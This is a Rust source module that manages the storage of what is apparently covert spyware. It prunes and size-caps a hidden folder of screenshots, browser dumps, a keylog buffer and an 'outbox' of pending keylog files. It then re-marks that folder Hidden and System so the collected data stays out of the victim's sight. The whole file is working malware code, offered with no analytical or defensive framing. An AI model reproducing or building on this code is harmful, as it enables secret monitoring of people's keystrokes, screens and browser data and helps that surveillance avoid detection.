//! Storage housekeeping: `clear_folder`, `_prune_dir`, `_trim_file_tail` and
//! `enforce_storage_limits` – keeps the hidden storage folder from growing forever.

use crate::utils::{self, log_message};
use std::time::{SystemTime, UNIX_EPOCH};

pub const MAX_SCREENSHOTS_BYTES: u64 = 500 * 1024 * 1024;
pub const MAX_SCREENSHOTS_AGE: u64 = 2 * 24 * 3600;
pub const MAX_OUTBOX_BYTES: u64 = 200 * 1024 * 1024;
pub const MAX_OUTBOX_AGE: u64 = 7 * 24 * 3600;
pub const MAX_KEYLOG_BUFFER_BYTES: u64 = 20 * 1024 * 1024;
pub const KEYLOG_BUFFER_KEEP_BYTES: u64 = 5 * 1024 * 1024;
pub const MAX_DEBUG_LOG_BYTES: u64 = 5 * 1024 * 1024;
pub const DEBUG_LOG_KEEP_BYTES: u64 = 1 * 1024 * 1024;

fn unix_secs(t: SystemTime) -> f64 {
    t.duration_since(UNIX_EPOCH)
        .map(|d| d.as_secs_f64())
        .unwrap_or(0.0)
}

/// Delete every screenshot, outbox file, browser dump and the keylog buffer.
pub fn clear_folder() {
    for dir in [utils::screenshot_dir(), utils::outbox_dir()] {
        if let Ok(entries) = std::fs::read_dir(&dir) {
            for entry in entries.flatten() {
                let _ = std::fs::remove_file(entry.path());
            }
        }
    }
    let _ = std::fs::remove_dir_all(utils::browser_dump_dir());
    let buffer = utils::keylog_buffer_path();
    if std::path::Path::new(&buffer).exists() {
        let _ = std::fs::write(&buffer, b"");
    }
}

/// Delete files older than `max_age_seconds`, then oldest-first until the folder
/// fits under `max_bytes`. Returns (deleted_count, freed_bytes).
pub fn prune_dir(path: &str, max_bytes: u64, max_age_seconds: u64, protect: &[&str]) -> (u64, u64) {
    let mut deleted: u64 = 0;
    let mut freed: u64 = 0;
    let now = unix_secs(SystemTime::now());

    let mut entries: Vec<(f64, u64, String)> = Vec::new();
    match std::fs::read_dir(path) {
        Ok(rd) => {
            for entry in rd.flatten() {
                let fp = entry.path();
                let name = entry.file_name().to_string_lossy().to_string();
                if protect.contains(&name.as_str()) {
                    continue;
                }
                let meta = match entry.metadata() {
                    Ok(m) if m.is_file() => m,
                    _ => continue,
                };
                let mtime = meta.modified().map(unix_secs).unwrap_or(now);
                // Don't touch files that are currently being written (very recent <5s)
                if now - mtime < 5.0 {
                    continue;
                }
                entries.push((mtime, meta.len(), fp.to_string_lossy().to_string()));
            }
        }
        Err(e) => {
            log_message(&format!("Error pruning {}: {}", path, e));
            return (0, 0);
        }
    }

    // 1. age-based pruning
    let mut keep: Vec<(f64, u64, String)> = Vec::new();
    for (mtime, size, fp) in entries {
        if now - mtime > max_age_seconds as f64 {
            match std::fs::remove_file(&fp) {
                Ok(_) => {
                    deleted += 1;
                    freed += size;
                }
                Err(_) => keep.push((mtime, size, fp)),
            }
        } else {
            keep.push((mtime, size, fp));
        }
    }

    // 2. size-based pruning (oldest first)
    let mut total: u64 = keep.iter().map(|(_, size, _)| *size).sum();
    if total > max_bytes {
        keep.sort_by(|a, b| a.0.partial_cmp(&b.0).unwrap_or(std::cmp::Ordering::Equal));
        for (_, size, fp) in keep {
            if total <= max_bytes {
                break;
            }
            if std::fs::remove_file(&fp).is_ok() {
                deleted += 1;
                freed += size;
                total = total.saturating_sub(size);
            }
        }
    }
    (deleted, freed)
}

/// If the file is larger than `max_bytes`, keep only the newest `keep_bytes` at the end.
pub fn trim_file_tail(path: &str, max_bytes: u64, keep_bytes: u64) -> bool {
    let meta = match std::fs::metadata(path) {
        Ok(m) => m,
        Err(_) => return false,
    };
    if meta.len() <= max_bytes {
        return false;
    }
    let data = match std::fs::read(path) {
        Ok(d) => d,
        Err(e) => {
            log_message(&format!("Error trimming {}: {}", path, e));
            return false;
        }
    };
    let start = data.len().saturating_sub(keep_bytes as usize);
    let mut tail = &data[start..];
    // Avoid cutting a multi-byte UTF-8 char in half: skip leading continuation bytes.
    for _ in 0..4 {
        if tail.is_empty() || (tail[0] & 0xC0) != 0x80 {
            break;
        }
        tail = &tail[1..];
    }
    match std::fs::write(path, tail) {
        Ok(_) => true,
        Err(e) => {
            log_message(&format!("Error trimming {}: {}", path, e));
            false
        }
    }
}

/// Keep outbox/screenshots from growing without bound and cap the keylog buffer.
pub fn enforce_storage_limits() {
    let (d1, f1) = prune_dir(
        &utils::screenshot_dir(),
        MAX_SCREENSHOTS_BYTES,
        MAX_SCREENSHOTS_AGE,
        &[],
    );
    let pending_name = utils::basename(&utils::keylog_pending_path());
    let (d2, f2) = prune_dir(
        &utils::outbox_dir(),
        MAX_OUTBOX_BYTES,
        MAX_OUTBOX_AGE,
        &[pending_name.as_str()],
    );

    if trim_file_tail(
        &utils::keylog_buffer_path(),
        MAX_KEYLOG_BUFFER_BYTES,
        KEYLOG_BUFFER_KEEP_BYTES,
    ) {
        log_message("Trimmed oversized keylog buffer");
    }

    let pending = utils::keylog_pending_path();
    if trim_file_tail(&pending, MAX_OUTBOX_BYTES, KEYLOG_BUFFER_KEEP_BYTES) {
        log_message("Trimmed oversized pending keylog file");
    }

    if trim_file_tail(
        &utils::debug_log(),
        MAX_DEBUG_LOG_BYTES,
        DEBUG_LOG_KEEP_BYTES,
    ) {
        log_message("Trimmed oversized debug log");
    }

    if d1 != 0 || d2 != 0 {
        log_message(&format!(
            "Storage limits: pruned {} screenshot(s) ({} bytes), {} outbox file(s) ({} bytes)",
            d1, f1, d2, f2
        ));
    }

    // Re-apply Hidden+System to files created since the last pass (no `cmd attrib`).
    utils::hide_storage();
}

